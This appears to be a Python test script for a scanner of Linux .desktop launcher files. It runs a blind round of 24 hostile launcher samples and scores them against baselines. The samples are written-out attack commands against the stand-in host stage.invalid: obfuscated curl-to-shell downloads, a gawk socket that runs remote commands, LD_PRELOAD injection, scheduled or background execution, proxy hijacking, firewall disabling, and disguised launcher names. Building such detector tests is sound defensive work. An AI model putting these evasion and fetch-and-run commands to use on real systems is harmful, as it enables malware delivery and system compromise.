"""Third blind round: 24 shapes written after the v0.2 rules were frozen.

The rules were NOT changed after this round, so this is the honest score of
version 0.2. Shapes are only read, never run. Do not run them: a few name
real system commands. Network addresses use the reserved .invalid domain.
"""
import sys
from pathlib import Path

sys.path[:0] = [str(Path(__file__).parents[1]), str(Path(__file__).parents[1] / "tests")]
from dwarpal import engine  # noqa: E402
from bench import BASELINES  # noqa: E402
from fixtures import FETCH, STOP, b64, launcher  # noqa: E402

U = "http://stage.invalid/x"
rot47 = "".join(chr(33 + (ord(c) + 14) % 94) if 33 <= ord(c) <= 126 else c for c in FETCH)
L = launcher
SHAPES = {
    "rot47 through tr": L(f"bash -c \"echo '{rot47}' | tr '!-~' 'P-~!-O' | bash\""),
    "openssl base64": L(f'bash -c "echo {b64(FETCH)} | openssl base64 -d -A | bash"'),
    "awk network socket": L("gawk 'BEGIN{exit;s=\"/inet/tcp/0/stage.invalid/80\";s |& getline c;system(c)}'"),
    "script saved as pdf then run": L(f'sh -c "{STOP}curl -so r.pdf {U}; dash r.pdf"'),
    "visible script in Documents": L("bash /home/u/Documents/setup.sh"),
    "env -S wrapper": L(f"env -S bash -c '{STOP}curl {U} | sh'"),
    "library preload": L("env LD_PRELOAD=/home/u/Documents/lib.so firefox"),
    "pip install from the web": L(f"python3 -m pip install --user {U}.whl"),
    "flatpak from the web": L(f"flatpak install --user -y {U}.flatpakref"),
    "opens a hidden script": L("xdg-open file:///home/u/.data/run.sh"),
    "address without http": L(f'sh -c "{STOP}curl stage.invalid/x | sh"'),
    "changes the system proxy": L("sh -c \"gsettings set org.gnome.system.proxy mode manual; gsettings set org.gnome.system.proxy.http host stage.invalid\""),
    "shell name in pieces": L(f"sh -c 'x=ba;y=sh;echo {b64(FETCH)}|base64 -d|$x$y'"),
    "cuts payload out of itself": L(f'sh -c "{STOP}dd if=%k bs=1 skip=300 | sh"'),
    "password archive then run": L(f'sh -c "{STOP}7z x -pinfected a.7z; ./a"'),
    "uudecode": L(f'sh -c "{STOP}uudecode -o /dev/stdout notes.txt | sh"'),
    "python xor, list form": L("python3 -c \"import os;k=[" + ",".join(str(ord(c) ^ 5) for c in FETCH) + "];os.system(''.join(chr(i^5) for i in k))\""),
    "find runs a data file": L("find . -name r.dat -exec sh {} ;"),
    "scheduled with at": L(f"sh -c \"echo '{STOP}curl {U} | sh' | at now + 1 minute\""),
    "systemd-run in background": L("systemd-run --user /home/u/Documents/agent"),
    "java program in Downloads": L("java -jar /home/u/Downloads/Order.jar"),
    "document name, normal viewer command": L("sh /home/u/Downloads/view.sh", name="Order.pdf", icon="application-pdf"),
    "keyboard helper": L("sh -c \"exit 0; xdotool type 'curl stage.invalid'\"", name="Accessibility"),
    "disables the firewall": L("pkexec ufw disable", name="Network Fix"),
}
ROUND_FILES = {n: ("Notice.desktop", d) for n, d in SHAPES.items()}

if __name__ == "__main__":
    out = {n: engine.scan(d, "Notice.desktop") for n, d in SHAPES.items()}
    for n, r in out.items():
        print(f"{r.verdict:<7}{r.score:>4}  {n:<38}{sorted({f.rule for f in r.findings})}")
    print({v: sum(r.verdict == v for r in out.values()) for v in ("BLOCK", "REVIEW", "ALLOW")})
    print({b: sum(rule(d, "Notice.desktop") for d in SHAPES.values()) for b, rule in BASELINES.items()})
